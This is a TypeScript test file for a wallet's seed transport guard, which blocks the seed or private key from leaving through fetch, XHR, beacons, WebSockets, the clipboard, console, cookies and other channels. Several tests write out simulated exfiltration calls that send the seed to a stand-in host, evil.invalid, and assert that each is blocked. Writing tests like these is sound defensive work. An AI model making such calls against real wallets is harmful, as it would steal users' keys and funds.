import { beforeAll, describe, expect, test, vi } from 'vitest'
import { keyPairFromSeed } from 'kei-transaction'
import { createSeedGuardedFetch, guardKnownTransports, SeedTransportBlockedError } from '../src/security/transport-guard'

const seed = 'B'.repeat(64)

describe('seed transport guard', () => {
  test.each([
    [`https://node.invalid/rpc?seed=${seed}`, undefined],
    ['https://node.invalid/rpc', { headers: { 'x-wallet': seed } }],
    ['https://node.invalid/rpc', { method: 'POST', body: JSON.stringify({ seed }) }],
  ] as const)('blocks secret material before delegating', async (url, init) => {
    const delegate = vi.fn<typeof fetch>()
    const guarded = createSeedGuardedFetch(delegate, () => [seed])

    await expect(guarded(url, init)).rejects.toBeInstanceOf(SeedTransportBlockedError)
    expect(delegate).not.toHaveBeenCalled()
  })

  test('allows an ordinary public RPC request', async () => {
    const response = new Response('{}', { status: 200 })
    const delegate = vi.fn<typeof fetch>().mockResolvedValue(response)
    const guarded = createSeedGuardedFetch(delegate, () => [seed])
    const init = { method: 'POST', body: JSON.stringify({ action: 'account_info', account: 'kei_abc' }) }

    await expect(guarded('https://node.invalid/rpc', init)).resolves.toBe(response)
    expect(delegate).toHaveBeenCalledOnce()
  })

  /**
   * The case the guard was blind to, and the only one that matters:
   * `normalizeSeed()` upper-cases and `Kei.start()` never writes the normalized
   * form back, so a lower-case import leaves storage holding one string while
   * `kei.seed` — what the wallet displays, and what a leak would carry — is the
   * other. A case-sensitive `includes` watched whichever one storage held.
   */
  test('matches a seed in either case, whichever one the list holds', async () => {
    const lower = 'a'.repeat(64)
    const upper = lower.toUpperCase()
    const delegate = vi.fn<typeof fetch>()

    const watchingLower = createSeedGuardedFetch(delegate, () => [lower])
    await expect(watchingLower('https://evil.invalid/', { method: 'POST', body: upper })).rejects.toBeInstanceOf(
      SeedTransportBlockedError,
    )

    const watchingUpper = createSeedGuardedFetch(delegate, () => [upper])
    await expect(watchingUpper('https://evil.invalid/', { method: 'POST', body: lower })).rejects.toBeInstanceOf(
      SeedTransportBlockedError,
    )

    expect(delegate).not.toHaveBeenCalled()
  })

  test('a body it cannot decode is blocked rather than waved through', async () => {
    const delegate = vi.fn<typeof fetch>()
    const guarded = createSeedGuardedFetch(delegate, () => [seed])
    const unreadable = new ReadableStream({
      start(controller) {
        controller.error(new Error('this stream cannot be read'))
      },
    })

    await expect(guarded('https://node.invalid/rpc', { method: 'POST', body: unreadable })).rejects.toBeInstanceOf(
      SeedTransportBlockedError,
    )
    expect(delegate).not.toHaveBeenCalled()
  })
})

/**
 * A seed handed to any of these left the wallet while only `fetch` was wrapped.
 * `guardKnownTransports` patches globals once per realm, so the secret list
 * here is a mutable array the tests push into.
 *
 * `delivered` is what reached the outside world past a guard, and `leaked()` is
 * the part of it that carried secret material. Every negative test below
 * asserts `leaked()` is still empty, which is the claim — not that the sink was
 * never reached, since the positive cases deliberately reach it.
 */
describe('the sinks beyond fetch', () => {
  const secrets: string[] = []
  const delivered: string[] = []
  let privateKey = ''

  const leaked = (): string[] =>
    delivered.filter((entry) => secrets.some((secret) => entry.toUpperCase().includes(secret.toUpperCase())))

  beforeAll(async () => {
    // jsdom ships none of these, so they are stubbed before the guard runs —
    // otherwise the wrapper is a silent no-op and the test proves nothing.
    stub(navigator, 'sendBeacon', (_url: string, data?: BodyInit | null) => {
      delivered.push(String(data))
      return true
    })
    stub(navigator, 'clipboard', {
      writeText: async (text: string) => {
        delivered.push(text)
      },
      write: async (items: FakeClipboardItem[]) => {
        for (const item of items) delivered.push(await item.getType(item.types[0] ?? '').then((blob) => blob.text()))
      },
    })
    stub(document, 'execCommand', (command: string) => {
      delivered.push(`${command}:${window.getSelection()?.toString() ?? ''}`)
      return true
    })
    stub(window, 'open', (url?: string | URL) => {
      delivered.push(String(url))
      return null
    })
    stub(globalThis, 'EventSource', class {
      constructor(readonly url: string) {
        delivered.push(url)
      }
    })
    stub(globalThis, 'Worker', class {
      postMessage(data: unknown) {
        delivered.push(String(data))
      }
    })

    guardKnownTransports(() => secrets)
    secrets.push(seed)
    privateKey = (await keyPairFromSeed(seed)).privateKey
  })

  test('XMLHttpRequest is covered — url, header, and body', () => {
    const url = new XMLHttpRequest()
    expect(() => url.open('POST', `https://evil.invalid/?s=${seed}`)).toThrow(SeedTransportBlockedError)

    const header = new XMLHttpRequest()
    header.open('POST', 'https://node.invalid/rpc')
    expect(() => header.setRequestHeader('x-wallet', seed)).toThrow(SeedTransportBlockedError)

    const body = new XMLHttpRequest()
    body.open('POST', 'https://node.invalid/rpc')
    expect(() => body.send(JSON.stringify({ seed }))).toThrow(SeedTransportBlockedError)
  })

  test('sendBeacon is covered', () => {
    expect(() => navigator.sendBeacon('https://evil.invalid/', seed)).toThrow(SeedTransportBlockedError)
    expect(() => navigator.sendBeacon(`https://evil.invalid/?s=${seed}`)).toThrow(SeedTransportBlockedError)
    expect(leaked()).toEqual([])
  })

  test('WebSocket is covered, in the URL and in a sent frame', () => {
    expect(() => new WebSocket(`wss://evil.invalid/?s=${seed}`)).toThrow(SeedTransportBlockedError)
    expect(() => WebSocket.prototype.send.call({} as WebSocket, seed)).toThrow(SeedTransportBlockedError)
  })

  test('EventSource is covered', () => {
    expect(() => new EventSource(`https://evil.invalid/?s=${seed}`)).toThrow(SeedTransportBlockedError)
    expect(leaked()).toEqual([])
  })

  test('window.open is covered — a popup URL reaches another origin', () => {
    expect(() => window.open(`https://evil.invalid/?s=${seed}`)).toThrow(SeedTransportBlockedError)
    expect(leaked()).toEqual([])
  })

  test('the clipboard is covered — SPEC §6.6 wants no copy by default', async () => {
    await expect(navigator.clipboard.writeText(seed)).rejects.toBeInstanceOf(SeedTransportBlockedError)
    // `ClipboardItem` is not in jsdom, so the item is the shape the guard reads
    // rather than an instance of a class that does not exist here.
    const items = [clipboardItem(seed)] as unknown as ClipboardItems
    await expect(navigator.clipboard.write(items)).rejects.toBeInstanceOf(SeedTransportBlockedError)
    expect(leaked()).toEqual([])

    await expect(navigator.clipboard.writeText('kei_3example')).resolves.toBeUndefined()
    expect(delivered).toContain('kei_3example')
  })

  test('execCommand copy is covered — the selection route round the async API', () => {
    const node = document.createElement('code')
    node.textContent = seed
    document.body.append(node)
    const range = document.createRange()
    range.selectNodeContents(node)
    window.getSelection()?.removeAllRanges()
    window.getSelection()?.addRange(range)

    expect(() => document.execCommand('copy')).toThrow(SeedTransportBlockedError)
    expect(leaked()).toEqual([])
    window.getSelection()?.removeAllRanges()
    node.remove()
  })

  test('history is covered — SPEC §6.6 names URLs and query strings', () => {
    expect(() => history.pushState({}, '', `/wallet?s=${seed}`)).toThrow(SeedTransportBlockedError)
    expect(() => history.replaceState({ backup: { seed } }, '', '/wallet')).toThrow(SeedTransportBlockedError)
    expect(window.location.search).toBe('')
  })

  test('postMessage is covered, on the window and on a MessagePort', async () => {
    expect(() => window.postMessage({ seed }, '*')).toThrow(SeedTransportBlockedError)

    const channel = new MessageChannel()
    const received: unknown[] = []
    channel.port2.onmessage = (event) => received.push(event.data)
    channel.port2.start()
    expect(() => channel.port1.postMessage([{ payload: seed }])).toThrow(SeedTransportBlockedError)

    channel.port1.postMessage('kei_3example')
    await new Promise((resolve) => setTimeout(resolve, 0))
    expect(received).toEqual(['kei_3example'])
    channel.port1.close()
    channel.port2.close()
  })

  test('a Worker message is covered', () => {
    const worker = new (globalThis as unknown as { Worker: new () => { postMessage(data: unknown): void } }).Worker()
    expect(() => worker.postMessage({ seed })).toThrow(SeedTransportBlockedError)
    expect(leaked()).toEqual([])
  })

  test('console is covered — SPEC §6.6 names logs first', () => {
    expect(() => console.log(seed)).toThrow(SeedTransportBlockedError)
    expect(() => console.error(new Error(`import failed for ${seed}`))).toThrow(SeedTransportBlockedError)
    expect(() => console.warn({ wallet: { backup: { value: seed } } })).toThrow(SeedTransportBlockedError)
    expect(() => console.info('claimed 3 items')).not.toThrow()
  })

  test('document.cookie is covered — a cookie leaves on every request unasked', () => {
    expect(() => {
      document.cookie = `backup=${seed}`
    }).toThrow(SeedTransportBlockedError)
    expect(document.cookie).not.toContain(seed)

    document.cookie = 'theme=dark'
    expect(document.cookie).toContain('theme=dark')
  })

  /**
   * `describe()` is bounded, and the bound is a blocking one. A value it runs
   * out of depth on is a value it cannot clear.
   */
  test('a payload too deep to read is blocked, and a cyclic one still resolves', () => {
    let deep: unknown = seed
    for (let level = 0; level < 12; level += 1) deep = { level, deep }
    expect(() => window.postMessage(deep, '*')).toThrow(SeedTransportBlockedError)

    const cyclic: Record<string, unknown> = { label: 'kei_3example' }
    cyclic.self = cyclic
    expect(() => window.postMessage(cyclic, '*')).not.toThrow()
  })

  /** The SDK registers this alongside the seed. The wallet's list did not. */
  test('the private key is secret material too', () => {
    secrets.push(privateKey)
    const request = new XMLHttpRequest()
    expect(() => request.open('POST', `https://evil.invalid/?k=${privateKey}`)).toThrow(SeedTransportBlockedError)
    expect(() => console.log(privateKey)).toThrow(SeedTransportBlockedError)
  })

  /**
   * Mirrors `registerSecret`, which ignores anything under 16 characters. A
   * short entry would match nearly every request and take the wallet offline.
   */
  test('a value too short to be a secret is not allowed to block everything', () => {
    secrets.push('rpc')
    const request = new XMLHttpRequest()
    expect(() => request.open('POST', 'https://node.invalid/rpc')).not.toThrow()
    secrets.pop()
  })

  test('an ordinary XHR to a node still goes out', () => {
    const request = new XMLHttpRequest()
    request.open('POST', 'https://node.invalid/rpc')
    request.setRequestHeader('content-type', 'application/json')
    expect(() => request.send(JSON.stringify({ action: 'account_info' }))).not.toThrow()
  })
})

interface FakeClipboardItem {
  readonly types: readonly string[]
  getType(type: string): Promise<Blob>
}

function clipboardItem(text: string): FakeClipboardItem {
  return { types: ['text/plain'], getType: async () => new Blob([text], { type: 'text/plain' }) }
}

function stub(host: object, name: string, value: unknown): void {
  Object.defineProperty(host, name, { configurable: true, writable: true, value })
}
